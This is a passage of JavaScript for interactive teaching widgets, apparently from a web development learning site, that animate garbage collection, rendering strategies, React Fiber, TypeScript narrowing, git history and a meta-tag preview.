  <p class="lbl" style="margin:14px 0 6px">Chat link card</p><div class="og-w" style="background:var(--soft);border-radius:12px;overflow:hidden;max-width:360px;border:1px solid var(--line)"></div></div></div><pre class="og-code"><code></code></pre>`);
  b.querySelectorAll('[data-k]').forEach(i=>i.value=v[i.dataset.k]);
  const host=u=>{try{return new URL(u).host}catch(e){return u}};
  const cut=(s,n)=>s.length>n?s.slice(0,n-1).trimEnd()+'…':s;
  const draw=()=>{const tl=v.t.length,dl=v.d.length;
    b.querySelector('.og-tc').innerHTML=`<b style="color:${tl>60?'var(--bad)':'var(--ok)'}">${tl}/60</b>`;b.querySelector('.og-dc').innerHTML=`<b style="color:${dl>155?'var(--bad)':dl<70?'var(--acc2)':'var(--ok)'}">${dl}/155</b>`;
    let path='';try{path=new URL(v.u).pathname.split('/').filter(Boolean).join(' › ')}catch(e){}
    b.querySelector('.og-g').innerHTML=`<div style="font-size:13px;color:var(--mute)">${esc(v.s)} <span style="opacity:.8">${esc(host(v.u))}${path?' › '+esc(path):''}</span></div><div style="font-size:19px;color:#4b6bfb;margin:4px 0;line-height:1.3">${esc(cut(v.t,60))}</div><div style="font-size:14px;color:var(--mute);line-height:1.5">${esc(cut(v.d,155))}</div>`;
    b.querySelector('.og-w').innerHTML=`<div style="height:150px;background:${v.c};display:grid;place-items:center;color:#fff;font:800 22px Inter">${esc(v.s)}</div><div style="padding:10px 12px"><div style="font-size:12.5px;color:var(--mute)">${esc(host(v.u))}</div><div style="font-weight:700;font-size:15px;margin:2px 0">${esc(cut(v.t,70))}</div><div style="font-size:13.5px;color:var(--mute)">${esc(cut(v.d,90))}</div></div>`;
    b.querySelector('.og-code code').textContent=`<title>${v.t}</title>\n<meta name="description" content="${v.d}">\n<link rel="canonical" href="${v.u}">\n<meta property="og:type" content="website">\n<meta property="og:site_name" content="${v.s}">\n<meta property="og:title" content="${v.t}">\n<meta property="og:description" content="${v.d}">\n<meta property="og:url" content="${v.u}">\n<meta property="og:image" content="${v.u.replace(/\/[^/]*$/,'')}/og.png">  <!-- 1200×630, absolute URL -->\n<meta name="twitter:card" content="summary_large_image">`;};
  b.addEventListener('input',e=>{const k=e.target.dataset.k;if(k){v[k]=e.target.value;draw();}});
  b.addEventListener('click',e=>{const t=e.target.closest('[data-c]');if(t){v.c=t.dataset.c;draw();}});
  draw();
};
VIZ.gcanim=el=>{
  const b=hd(el,'Animated: mark-and-sweep garbage collection','Step through one GC cycle: mark everything reachable from the roots, then sweep the rest. The last steps show a classic leak.');
  const N={win:['window','root',0.08,0.22],stk:['call stack','root',0.08,0.62],A:['appState','obj',0.4,0.15],B:['user','obj',0.4,0.5],C:['cart','obj',0.72,0.32],D:['oldModal','obj',0.48,0.86],E:['onClose','obj',0.78,0.86],G:['resize listener','obj',0.4,0.15],F:['detached <div>','obj',0.72,0.15]};
  const E0=[['win','A'],['stk','B'],['A','C'],['B','C'],['D','E'],['E','D']];
  const S=[
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:[],dead:[],cap:'The heap holds objects linked by references. <b>Roots</b> are always reachable: globals (window) and the call stack. oldModal and onClose reference each other, but nothing else references them.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk'],dead:[],cap:'<b>Mark phase</b> starts at the roots.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B'],dead:[],cap:'Follow every reference from the roots: appState and user are reachable, so they’re marked live.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B','C'],dead:[],cap:'cart is reachable through both. Marking is a graph traversal, so each object is visited once.'},
    {nodes:['win','stk','A','B','C','D','E'],edges:E0,mark:['win','stk','A','B','C'],dead:['D','E'],cap:'Marking is done. oldModal and onClose were <b>never reached</b>. They reference each other, but a cycle doesn’t keep anything alive; only reachability from a root does.'},
    {nodes:['win','stk','A','B','C'],edges:E0.slice(0,4),mark:['win','stk','A','B','C'],dead:[],cap:'<b>Sweep phase</b>: unmarked objects are freed. Real engines also compact memory and do much of this work incrementally and concurrently to avoid long pauses.'},
    {nodes:['win','stk','B','C','G','F'],edges:[['stk','B'],['B','C'],['win','G'],['G','F']],mark:['win','stk','B','C','G','F'],dead:[],cap:'<b>A leak:</b> a component added a resize listener on window and was unmounted without removing it. The listener’s closure references the component’s DOM node, so the <b>detached &lt;div&gt;</b> stays reachable from window and is never collected.'},
    {nodes:['win','stk','B','C','G','F'],edges:[['stk','B'],['B','C'],['G','F']],mark:['win','stk','B','C'],dead:['G','F'],cap:'<b>The fix:</b> removeEventListener (or abort its AbortController signal) in the effect cleanup. With the window reference gone, the listener and the detached node become unreachable and the next GC frees them.'}];
  stepPlayer(b,{h:330,states:S,render:(svg,s,d,W)=>{
    const H=330,px=n=>Math.max(70,Math.min(W-70,N[n][2]*W)),py=n=>24+N[n][3]*(H-60),nw=n=>Math.min(W*0.26,N[n][0].length*7.4+26);
    const st=n=>s.dead.includes(n)?'dead':s.mark.includes(n)?'live':'idle';
    const col={idle:'var(--line2)',live:'var(--c2)',dead:'var(--bad)'};
    svg.selectAll('path.e').data(s.edges,e=>e.join('>')).join(en=>en.append('path').attr('class','e').attr('fill','none').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.transition().duration(d).attr('opacity',0).remove())
      .transition().duration(d).attr('opacity',1).attr('stroke',e=>s.mark.includes(e[0])&&s.mark.includes(e[1])?'var(--c2)':'var(--line2)')
      .attr('d',e=>{const x1=px(e[0]),y1=py(e[0]),x2=px(e[1]),y2=py(e[1]);const bend=(e[0]==='E'||e[0]==='D')?(e[0]==='D'?-22:22):0;return `M${x1},${y1+bend*0}Q${(x1+x2)/2},${(y1+y2)/2+bend} ${x2},${y2}`;});
    const g=svg.selectAll('g.n').data(s.nodes,k=>k).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0).attr('transform',k=>`translate(${px(k)},${py(k)})`);e.append('rect').attr('rx',8).attr('height',34).attr('y',-17);e.append('text').attr('text-anchor','middle').attr('y',5).attr('font-size',13).style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(d).attr('opacity',0).attr('transform',k=>`translate(${px(k)},${py(k)}) scale(.6)`).remove());
    g.raise();
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>N[k][1]==='root'?'var(--band)':st(k)==='live'?'color-mix(in srgb, var(--c2) 18%, var(--panel))':st(k)==='dead'?'color-mix(in srgb, var(--bad) 14%, var(--panel))':'var(--panel)').attr('stroke',k=>N[k][1]==='root'?'var(--band)':col[st(k)]).attr('stroke-width',k=>st(k)==='idle'?1:2);
    g.select('text').text(k=>N[k][0]).attr('fill',k=>N[k][1]==='root'?'#fff':'var(--ink)');
    g.transition().duration(d).attr('opacity',1).attr('transform',k=>`translate(${px(k)},${py(k)})`);
  }});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--band);background:var(--band)"></i>Root</span><span><i style="border-color:var(--c2)"></i>Marked reachable</span><span><i style="border-color:var(--bad)"></i>Unreachable, will be freed</span>';b.appendChild(lg);
};
VIZ.renderrace=el=>{
  const b=hd(el,'Animated: rendering strategies race','Press Play to load the same product page five ways over about 2 seconds on a mid-range phone. Watch when content first appears (●) and when the page becomes interactive (◆).');
  const R=[
    {n:'CSR (SPA)',s:[['n',0,8],['j',8,45],['n',45,70],['j',70,78]],c:78,i:78,note:'empty shell, then JS, then data'},
    {n:'SSR',s:[['s',0,40],['n',40,48],['j',48,80]],c:48,i:80,note:'server renders with data, then hydrates'},
    {n:'SSG / ISR',s:[['n',0,8],['j',8,40]],c:8,i:40,note:'prebuilt HTML from the CDN'},
    {n:'Streaming SSR',s:[['s',0,6],['n',6,10],['s',10,42],['j',10,45]],c:10,i:45,note:'shell first, slow parts streamed in'},
    {n:'PPR',s:[['n',0,8],['s',8,38],['j',8,36]],c:8,i:36,note:'static shell from CDN, dynamic holes streamed'}];
  const C={s:'var(--c1)',n:'var(--c2)',j:'var(--c3)'};
  timePlayer(b,{h:330,duration:7000,ms:2000,draw:(svg,t,W)=>{
    const T=t*100,x0=W<560?96:130,x1=W-16,sx=v=>x0+(x1-x0)*v/100,rh=50,y0=26;
    svg.selectAll('text.rl').data(R).join('text').attr('class','rl').attr('x',10).attr('y',(r,i)=>y0+i*rh+19).attr('font-size',W<560?11.5:13).attr('font-weight',600).attr('fill','var(--ink)').text(r=>r.n);
    svg.selectAll('text.rn').data([]).join('text').attr('class','rn').attr('x',10).attr('y',(r,i)=>y0+i*rh+35).attr('font-size',11).attr('fill','var(--mute)').text(r=>r.note.length>20?r.note.slice(0,19)+'…':r.note);
    svg.selectAll('rect.tr').data(R).join('rect').attr('class','tr').attr('x',x0).attr('y',(r,i)=>y0+i*rh+4).attr('width',x1-x0).attr('height',24).attr('rx',5).attr('fill','var(--soft)');
    const segs=R.flatMap((r,i)=>r.s.map((s,j)=>({k:i+'-'+j,i,c:C[s[0]],a:s[1],z:s[2],lane:r.s.filter(q=>q[1]<s[2]&&q[2]>s[1]).length>1?(s[0]==='j'?1:0):-1})));
    svg.selectAll('rect.sg').data(segs,s=>s.k).join('rect').attr('class','sg').attr('rx',4).attr('fill',s=>s.c)
      .attr('y',s=>y0+s.i*rh+4+(s.lane===1?12:0)).attr('height',s=>s.lane>=0?12:24)
      .attr('x',s=>sx(s.a)).attr('width',s=>Math.max(0,sx(Math.min(T,s.z))-sx(s.a)));
    const mk=R.flatMap((r,i)=>[{k:'c'+i,i,v:r.c,sh:'c'},{k:'i'+i,i,v:r.i,sh:'i'}]);
    svg.selectAll('path.mk').data(mk,m=>m.k).join('path').attr('class','mk')
      .attr('d',m=>m.sh==='c'?d3.symbol(d3.symbolCircle,90)():d3.symbol(d3.symbolDiamond,110)())
      .attr('transform',m=>`translate(${sx(m.v)},${y0+m.i*rh+16})`).attr('fill',m=>m.sh==='c'?'var(--ok)':'var(--acc)').attr('stroke','var(--panel)').attr('stroke-width',1.5)
      .attr('opacity',m=>T>=m.v?1:0);
    svg.selectAll('line.ph').data([0]).join('line').attr('class','ph').attr('stroke','var(--ink)').attr('stroke-width',1.5).attr('x1',sx(T)).attr('x2',sx(T)).attr('y1',16).attr('y2',y0+R.length*rh);
    const ax=[0,25,50,75,100];
    svg.selectAll('text.ax').data(ax).join('text').attr('class','ax').attr('x',v=>sx(v)).attr('y',y0+R.length*rh+16).attr('text-anchor',(v,i)=>i===0?'start':i===4?'end':'middle').attr('font-size',11).attr('fill','var(--mute)').text(v=>v*20+' ms');
    const L=[['Server work','var(--c1)'],['Network','var(--c2)'],['JS download, run, hydrate','var(--c3)']];
    svg.selectAll('g.lg').data(L).join(en=>{const g=en.append('g').attr('class','lg');g.append('rect').attr('width',12).attr('height',12).attr('rx',3);g.append('text').attr('x',17).attr('y',10.5).attr('font-size',11.5).attr('fill','var(--mute)');return g;})
      .attr('transform',(l,i)=>`translate(${x0+i*(W<560?(W-x0)/3:Math.min(170,(W-x0-165)/2))},2)`).call(g=>{g.select('rect').attr('fill',l=>l[1]);g.select('text').text(l=>W<560?l[0].split(' ')[0]:l[0]);});
  },caption:t=>{const T=t*100;
    if(T<9)return '<b>0–180 ms.</b> The CDN answers SSG and PPR almost instantly with prebuilt HTML. CSR also gets HTML quickly, but it’s an empty shell. SSR is still rendering on the server.';
    if(T<45)return '<b>Content is visible</b> for SSG, PPR and the streaming shell. SSR shows content at ~960 ms, once the server has fetched data and rendered. CSR is still downloading JavaScript, with a blank or spinner screen.';
    if(T<79)return '<b>Hydration.</b> SSG, PPR and streaming pages are already interactive. SSR content is visible but not yet interactive while its JS hydrates: clicks in this gap feel broken. CSR is now fetching data from the browser.';
    if(T<99.5)return '<b>CSR finally renders</b> at ~1.56 s, after JS and a client-side data request. Its first content and interactivity arrive together, but late.';
    return '<b>Summary.</b> Static and PPR win first paint; streaming hides slow data behind a fast shell; SSR is fresh but waits for the server; CSR waits for JS and then data. Real numbers depend on data latency and bundle size: measure your own pages.';}});
};

VIZ.radio=el=>{
  const b=hd(el,'Stepper: the RADIO framework in a 45-minute round','Step through how to spend the interview, using "design a news feed" as the running example.');
  const P=[['R','Requirements',5],['A','Architecture',7],['D','Data model',5],['I','Interface',7],['O','Optimisations',20]];
  const S=[
    {k:-1,cap:'Five steps, roughly in this order. The bar widths show a typical time split in a 45-minute round: the deep dives at the end are where seniority shows, so keep the first four brisk.'},
    {k:0,cap:'<b>Requirements (~5 min).</b> Ask what changes the design: content types (text, images, video), interactions (like, comment, post), live updates, devices and networks, SEO, a11y and languages. Write functional, non-functional and out-of-scope lists.'},
    {k:1,cap:'<b>Architecture (~7 min).</b> Draw boxes: SSR the first page, a virtualised FeedList of PostCards, a Composer, a query cache for server state, an API client, an SSE connection for new posts, a CDN for media.'},
    {k:2,cap:'<b>Data model (~5 min).</b> Post, User, Media and a FeedPage of post ids with a nextCursor. Normalise posts and users so a like updates everywhere. Decide what’s in the URL, the cache and local state.'},
    {k:3,cap:'<b>Interface (~7 min).</b> GET /feed?cursor&limit, POST and DELETE /posts/:id/like, POST /posts with an idempotency key, an SSE stream for new posts. Component props: PostCard({ post, onLike }).'},
    {k:4,cap:'<b>Optimisations (~20 min).</b> Pick the deep dives that matter: infinite scroll with IntersectionObserver, virtualisation, image strategy, optimistic likes with rollback, new-posts banner, a11y (role="feed"), offline cache, error states, performance budgets.'},
    {k:5,cap:'<b>Wrap up (last minute).</b> Summarise the design, name the trade-offs you made and what you’d do with more time (monitoring, testing strategy, rollout behind a flag).'}];
  stepPlayer(b,{h:200,states:S,render:(svg,s,d,W)=>{
    const tot=P.reduce((a,p)=>a+p[2],0),x0=10,w=W-20;let acc=0;
    const D=P.map((p,i)=>{const o={i,l:p[0],n:p[1],m:p[2],x:x0+w*acc/tot,w:w*p[2]/tot};acc+=p[2];return o;});
    const g=svg.selectAll('g.st').data(D).join(en=>{const e=en.append('g').attr('class','st');e.append('rect').attr('rx',8).attr('y',40).attr('height',90);e.append('text').attr('class','big').attr('y',88).attr('text-anchor','middle').attr('font-size',30).attr('font-weight',800);e.append('text').attr('class','nm').attr('y',114).attr('text-anchor','middle').attr('font-size',12);e.append('text').attr('class','mn').attr('y',156).attr('text-anchor','middle').attr('font-size',12);return e;});
    const on=x=>s.k===x.i||s.k===5;
    g.select('rect').attr('x',x=>x.x+2).attr('width',x=>Math.max(0,x.w-4)).transition().duration(d)
      .attr('fill',x=>on(x)?'color-mix(in srgb, var(--mc, var(--acc)) 22%, var(--panel))':s.k<0?'var(--panel)':x.i<s.k?'var(--soft)':'var(--panel)')
      .attr('stroke',x=>on(x)?'var(--mc, var(--acc))':'var(--line)').attr('stroke-width',x=>on(x)?2.5:1);
    g.select('text.big').attr('x',x=>x.x+x.w/2).text(x=>x.l).attr('fill',x=>on(x)?'var(--ink)':'var(--mute)');
    g.select('text.nm').attr('x',x=>x.x+x.w/2).text(x=>x.n.length*6.8+10<x.w?x.n:x.w>50?x.n.slice(0,Math.max(3,Math.floor(x.w/7.5)-1))+'…':'').attr('fill','var(--mute)');
    g.select('text.mn').attr('x',x=>x.x+x.w/2).text(x=>'~'+x.m+' min').attr('fill',x=>on(x)?'var(--ink)':'var(--mute)');
    svg.selectAll('text.ttl').data([0]).join('text').attr('class','ttl').attr('x',10).attr('y',24).attr('font-size',13).attr('fill','var(--mute)').text(s.k<0?'A 45-minute round':s.k===5?'All five steps, then summarise':'Now: '+P[s.k][1]);
  }});
};

VIZ.clientarch=el=>{
  const b=hd(el,'Stepper: how a modern client architecture handles a request','Follow data through the layers of a typical React or Next.js app: first load, a user action, a real-time update, and the platform services watching it all.');
  const N={
    cdn:['CDN','delivery',0.1,0.15],srv:['Server / RSC','delivery',0.1,0.55],
    view:['View: pages, features, design system','view',0.5,0.08],
    sc:['Server-state cache','state',0.3,0.36],url:['URL state','state',0.5,0.36],ui:['UI / global store','state',0.7,0.36],
    api:['API client','data',0.4,0.66],rt:['Real-time (SSE / WS)','data',0.66,0.66],
    be:['Backend / BFF','ext',0.5,0.92],obs:['Monitoring and flags','plat',0.89,0.15]};
  const S=[
    {on:Object.keys(N),e:[],cap:'The layers: delivery (CDN, server rendering), the view, state split by kind, a single API client and a real-time channel, the backend or BFF, and platform services. Each box has one responsibility.'},
    {on:['cdn','srv','be','view'],e:[['cdn','srv'],['srv','be'],['srv','view']],cap:'<b>First load.</b> The CDN serves static assets and cached HTML; for dynamic routes the server (SSR or Server Components) fetches from the backend and sends HTML, so content shows before client JS runs.'},
    {on:['view','sc','url'],e:[['srv','sc'],['sc','view'],['url','view']],cap:'<b>Hydration.</b> Data fetched on the server seeds the client cache, so the client doesn’t refetch it. Filters and tabs are read from the URL. The view becomes interactive.'},
    {on:['view','ui','sc','api','be'],e:[['view','ui'],['view','sc'],['sc','api'],['api','be']],cap:'<b>A user likes a post.</b> The view updates the server-state cache optimistically and calls a mutation; the API client adds auth, retries and error normalisation before calling the backend.'},
    {on:['be','api','sc','view'],e:[['be','api'],['api','sc'],['sc','view']],cap:'<b>The response</b> reconciles the cache (or rolls back on failure), and every component reading that post re-renders from the same normalised entry.'},
    {on:['be','rt','sc','view'],e:[['be','rt'],['rt','sc'],['sc','view']],cap:'<b>A real-time event</b> (new comment) arrives over SSE or a WebSocket. The connection manager writes it into the same cache instead of keeping a separate copy, so there’s one source of truth.'},
    {on:['obs','view','api'],e:[['view','obs'],['api','obs']],cap:'<b>Platform services</b> watch everything: errors and Web Vitals from the view, API failures and latency from the client, and feature flags that decide what the view renders.'}];
  const col={delivery:'var(--c2)',view:'var(--c1)',state:'var(--c3)',data:'var(--c4)',ext:'var(--mute)',plat:'var(--acc)'};
  stepPlayer(b,{h:360,states:S,render:(svg,s,d,W)=>{
    const H=360,narrow=W<560,px=k=>Math.max(nw(k)/2+6,Math.min(W-nw(k)/2-6,N[k][2]*W)),py=k=>22+N[k][3]*(H-50),nw=k=>Math.min(narrow?W*0.3:(k==='view'?W*0.4:W*0.22),N[k][0].length*6.6+20),lab=k=>{const t=N[k][0];const mx=Math.floor((nw(k)-12)/6.4);return t.length>mx?t.slice(0,mx-1)+'…':t;};
    const ed=svg.selectAll('line.e').data(s.e,e=>e.join('>')).join(en=>en.append('line').attr('class','e').attr('stroke','var(--acc)').attr('stroke-width',2.5).attr('marker-end','url(#caarr)').attr('opacity',0),up=>up,ex=>ex.remove());
    if(svg.select('defs').empty()){svg.append('defs').append('marker').attr('id','caarr').attr('viewBox','0 0 10 10').attr('refX',9).attr('refY',5).attr('markerWidth',7).attr('markerHeight',7).attr('orient','auto').append('path').attr('d','M0,0L10,5L0,10z').attr('fill','var(--acc)');}
    ed.each(function(e){const a=e[0],z=e[1],x1=px(a),y1=py(a),x2=px(z),y2=py(z),L=Math.hypot(x2-x1,y2-y1)||1,ux=(x2-x1)/L,uy=(y2-y1)/L,sh=20;d3.select(this).attr('x1',x1+ux*sh).attr('y1',y1+uy*sh).attr('x2',x2-ux*sh).attr('y2',y2-uy*sh);}).transition().duration(d).attr('opacity',1);
    const g=svg.selectAll('g.n').data(Object.keys(N),k=>k).join(en=>{const e=en.append('g').attr('class','n');e.append('rect').attr('rx',8).attr('height',32).attr('y',-16);e.append('text').attr('text-anchor','middle').attr('y',4.5).attr('font-size',12);return e;});
    g.raise();
    g.attr('transform',k=>`translate(${px(k)},${py(k)})`);
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>s.on.includes(k)?`color-mix(in srgb, ${col[N[k][1]]} 18%, var(--panel))`:'var(--panel)').attr('stroke',k=>s.on.includes(k)?col[N[k][1]]:'var(--line)').attr('stroke-width',k=>s.on.includes(k)?2:1).attr('opacity',k=>s.on.includes(k)?1:0.55);
    g.select('text').text(lab).attr('fill',k=>s.on.includes(k)?'var(--ink)':'var(--mute)');
  }});
};

VIZ.fiberwalk=el=>{
  const b=hd(el,'Stepper: the Fiber work loop','A state update in List. Step through how React walks the work-in-progress tree with beginWork (going down) and completeWork (coming back up), then commits.');
  const N={App:[0.5,0.12],Header:[0.25,0.45],List:[0.72,0.45],A:[0.56,0.8],B:[0.88,0.8]},LBL={App:'App',Header:'Header',List:'List (setState)',A:'Item A',B:'Item B'};
  const E=[['App','Header'],['App','List'],['List','A'],['List','B']];
  const st=(o)=>Object.assign({App:'idle',Header:'idle',List:'idle',A:'idle',B:'idle'},o);
  const S=[
    {s:st({}),cur:null,cap:'setCount() in List schedules an update with a lane (priority) and marks List and its ancestors as having pending work. React starts the work loop at the root.'},
    {s:st({App:'bail'}),cur:'App',cap:'<b>beginWork(App).</b> App’s props, state and context are unchanged, so it <b>bails out</b>: React doesn’t call App(), it just clones its child fibers into the work-in-progress tree and continues.'},
    {s:st({App:'bail',Header:'skip'}),cur:'Header',cap:'<b>Header</b> has no pending work and unchanged props, so its whole subtree is skipped. This is the same bailout that React.memo enables for components whose parent did render.'},
    {s:st({App:'bail',Header:'skip',List:'begin'}),cur:'List',cap:'<b>beginWork(List).</b> List has an update: React calls List(), processes the hook queue to get the new state, and reconciles the returned children against the old fibers (by key).'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'begin'}),cur:'A',cap:'<b>beginWork(Item A).</b> Its props changed, so it renders. It has no children, so the loop immediately calls completeWork.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done'}),cur:'A',cap:'<b>completeWork(Item A).</b> Prepare the host DOM changes (diff props) and record effect flags. Next, move to the <b>sibling</b>.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done'}),cur:'A',yield:true,cap:'<b>Time slice check.</b> If this is a transition and ~5ms have passed, the scheduler <b>yields</b> to the browser here so it can handle input and paint. An urgent update could even interrupt and restart this render. A click-priority update wouldn’t yield.'},
    {s:st({App:'bail',Header:'skip',List:'begin',A:'done',B:'begin'}),cur:'B',cap:'<b>beginWork(Item B)</b>, then completeWork(Item B).'},
    {s:st({App:'bail',Header:'skip',List:'done',A:'done',B:'done'}),cur:'List',cap:'No more siblings, so return to the parent: <b>completeWork(List)</b> bubbles its children’s flags up (subtreeFlags), so commit knows where work is.'},
    {s:st({App:'done',Header:'skip',List:'done',A:'done',B:'done'}),cur:'App',cap:'<b>completeWork(App)</b>. The work-in-progress tree is complete. Nothing has touched the DOM yet, and this whole render could still be thrown away.'},
    {s:st({App:'done',Header:'skip',List:'done',A:'done',B:'done'}),cur:null,commit:true,cap:'<b>Commit</b>, synchronously: apply DOM mutations for Item A and B, attach refs, run layout effects, then swap <b>current ⇄ work-in-progress</b>. After paint, passive effects (useEffect) run.'}];
  const col={idle:'var(--line2)',bail:'var(--c2)',skip:'var(--mute)',begin:'var(--c3)',done:'var(--ok)'};
  const fill={idle:'var(--panel)',bail:'color-mix(in srgb, var(--c2) 14%, var(--panel))',skip:'var(--soft)',begin:'color-mix(in srgb, var(--c3) 22%, var(--panel))',done:'color-mix(in srgb, var(--ok) 18%, var(--panel))'};
  stepPlayer(b,{h:300,states:S,render:(svg,s,d,W)=>{
    const H=300,lb=k=>W<480&&k==='List'?'List *':LBL[k],nw=k=>Math.min(W*0.32,lb(k).length*7.8+22),px=k=>Math.max(nw(k)/2+6,Math.min(W-nw(k)/2-6,N[k][0]*W)),py=k=>20+N[k][1]*(H-50);
    svg.selectAll('line.e').data(E).join('line').attr('class','e').attr('stroke','var(--line2)').attr('stroke-width',1.5).attr('x1',e=>px(e[0])).attr('y1',e=>py(e[0])+16).attr('x2',e=>px(e[1])).attr('y2',e=>py(e[1])-16);
    const g=svg.selectAll('g.n').data(Object.keys(N)).join(en=>{const e=en.append('g').attr('class','n');e.append('rect').attr('class','ring').attr('rx',11).attr('height',44).attr('y',-22).attr('fill','none').attr('stroke','var(--acc)').attr('stroke-width',2.5);e.append('rect').attr('class','box').attr('rx',8).attr('height',34).attr('y',-17);e.append('text').attr('text-anchor','middle').attr('y',5).attr('font-size',13).style('font-family','JetBrains Mono,monospace');return e;});
    g.attr('transform',k=>`translate(${px(k)},${py(k)})`);
    g.select('rect.ring').attr('x',k=>-nw(k)/2-5).attr('width',k=>nw(k)+10).transition().duration(d).attr('opacity',k=>s.cur===k?1:0);
    g.select('rect.box').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('fill',k=>s.commit?fill.done:fill[s.s[k]]).attr('stroke',k=>col[s.s[k]]).attr('stroke-width',k=>s.s[k]==='idle'?1:2).attr('opacity',k=>s.s[k]==='skip'?0.6:1);
    g.select('text').text(lb).attr('fill','var(--ink)');
    const tag=s.yield?'⏸ yield to the browser':s.commit?'✓ commit: WIP becomes current':'';
    svg.selectAll('text.tag').data([0]).join('text').attr('class','tag').attr('x',10).attr('y',H-10).attr('font-size',13).attr('font-weight',600).attr('fill','var(--acc)').text(tag);
  }});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c2)"></i>Bailed out (cloned)</span><span><i style="border-color:var(--mute)"></i>Subtree skipped</span><span><i style="border-color:var(--c3)"></i>beginWork</span><span><i style="border-color:var(--ok)"></i>completeWork done</span>';b.appendChild(lg);
};
// Generic "boxes and lines" stepper. N: {id:[label,x,y]} with x,y from 0 to 1. Each state lists node ids by status.
function flowViz(b,o){
  const st=(s,k)=>(s.cur||[]).includes(k)?'cur':(s.bad||[]).includes(k)?'bad':(s.ok||[]).includes(k)?'ok':(s.off||[]).includes(k)?'off':'idle';
  const col={cur:'var(--acc)',ok:'var(--ok)',bad:'var(--bad)',off:'var(--line2)',idle:'var(--line2)'};
  stepPlayer(b,{h:o.h,states:o.states,render:(svg,s,d,W)=>{
    const H=o.h,ids=Object.keys(o.N).filter(k=>!(s.hide||[]).includes(k)),lab=k=>(s.label&&s.label[k])||o.N[k][0];
    const fs=W<480?11.5:13,nw=k=>Math.max(34,lab(k).length*fs*0.62+20),px=k=>Math.max(nw(k)/2+4,Math.min(W-nw(k)/2-4,o.N[k][1]*W)),py=k=>42+o.N[k][2]*(H-64);
    const E=(s.edges||o.E).filter(e=>ids.includes(e[0])&&ids.includes(e[1])),key=e=>e[0]+'>'+e[1],hot=e=>(s.hot||[]).some(h=>h[0]===e[0]&&h[1]===e[1]);
    svg.selectAll('line.e').data(E,key).join('line').attr('class','e').attr('x1',e=>px(e[0])).attr('y1',e=>py(e[0])).attr('x2',e=>px(e[1])).attr('y2',e=>py(e[1])).attr('stroke',e=>hot(e)?'var(--acc)':'var(--line2)').attr('stroke-width',e=>hot(e)?3:1.5).attr('stroke-dasharray',e=>(s.dash||[]).some(h=>h[0]===e[0]&&h[1]===e[1])?'5 4':null);
    const g=svg.selectAll('g.n').data(ids,k=>k).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0);e.append('rect').attr('rx',8).attr('height',32).attr('y',-16);e.append('text').attr('class','l').attr('text-anchor','middle').attr('y',4.5).style('font-family','JetBrains Mono,monospace');e.append('text').attr('class','t').attr('text-anchor','middle').attr('y',-23).attr('font-weight',700);return e;});
    g.raise().attr('transform',k=>`translate(${px(k)},${py(k)})`).transition().duration(d).attr('opacity',k=>st(s,k)==='off'?0.4:1);
    g.select('rect').attr('x',k=>-nw(k)/2).attr('width',nw).transition().duration(d).attr('stroke',k=>col[st(s,k)]).attr('stroke-width',k=>['idle','off'].includes(st(s,k))?1.2:2.4).attr('fill',k=>['idle','off'].includes(st(s,k))?'var(--panel)':`color-mix(in srgb, ${col[st(s,k)]} 15%, var(--panel))`);
    g.select('text.l').text(lab).attr('font-size',fs).attr('fill','var(--ink)').attr('text-decoration',k=>st(s,k)==='off'?'line-through':null);
    g.select('text.t').text(k=>(s.tag&&s.tag[k])||'').attr('font-size',fs).attr('fill','var(--acc)');
  }});
}

VIZ.narrowing=el=>{
  const b=hd(el,'Animated: control-flow narrowing','Each check removes members from the union. Watch what is left for the next line.');
  const N={chk:['v: string | number | Date | null',0.5,0.05],s:['string',0.14,0.8],n:['number',0.4,0.8],d:['Date',0.64,0.8],z:['null',0.87,0.8]},E=[['chk','s'],['chk','n'],['chk','d'],['chk','z']];
  const L=t=>({chk:t});
  flowViz(b,{h:230,N,E,states:[
    {cur:['chk'],cap:'The parameter can be any of <b>four</b> types. You can only use what all four share, which is almost nothing.'},
    {label:L('if (v === null) return'),cur:['z'],hot:[['chk','z']],cap:'<b>v === null</b> is true only for null. Inside this branch, v is <code>null</code>, and the function returns.'},
    {label:L("if (typeof v === 'string')"),cur:['s'],off:['z'],hot:[['chk','s']],edges:E.slice(0,3),cap:'null is gone. Inside this branch v is <b>string</b>, so <code>v.trim()</code> is allowed.'},
    {label:L('if (v instanceof Date)'),cur:['d'],off:['z','s'],hot:[['chk','d']],edges:[E[1],E[2]],cap:'After that return, v is <code>number | Date</code>. <b>instanceof</b> picks out Date.'},
    {label:L('v.toFixed(2)'),ok:['n'],off:['z','s','d'],hot:[['chk','n']],edges:[E[1]],cap:'Only <b>number</b> is left, so <code>toFixed</code> compiles with no cast.'},
    {label:L('const x: never = v'),off:['z','s','d','n'],edges:[],cap:'If number were handled too, nothing would remain: v is <b>never</b>. Assigning it to a never variable is how you make the compiler check that every case is covered.'}]});
};

VIZ.gitgraph=el=>{
  const b=hd(el,'Animated: merge and rebase','Boxes are commits and labels are branches. Compare the history each command leaves behind.');
  const N={A:['A',0.08,0.35],B:['B',0.27,0.35],C:['C',0.46,0.35],D:['D',0.4,0.95],F:['E',0.6,0.95],M:['M',0.82,0.35],D2:["D'",0.66,0.35],F2:["E'",0.86,0.35]};
  const base=[['A','B'],['B','C'],['B','D'],['D','F']];
  flowViz(b,{h:220,N,E:base,states:[
    {hide:['C','D','F','M','D2','F2'],tag:{B:'main'},cur:['B'],cap:'Two commits. <b>main</b> is only a label pointing at B.'},
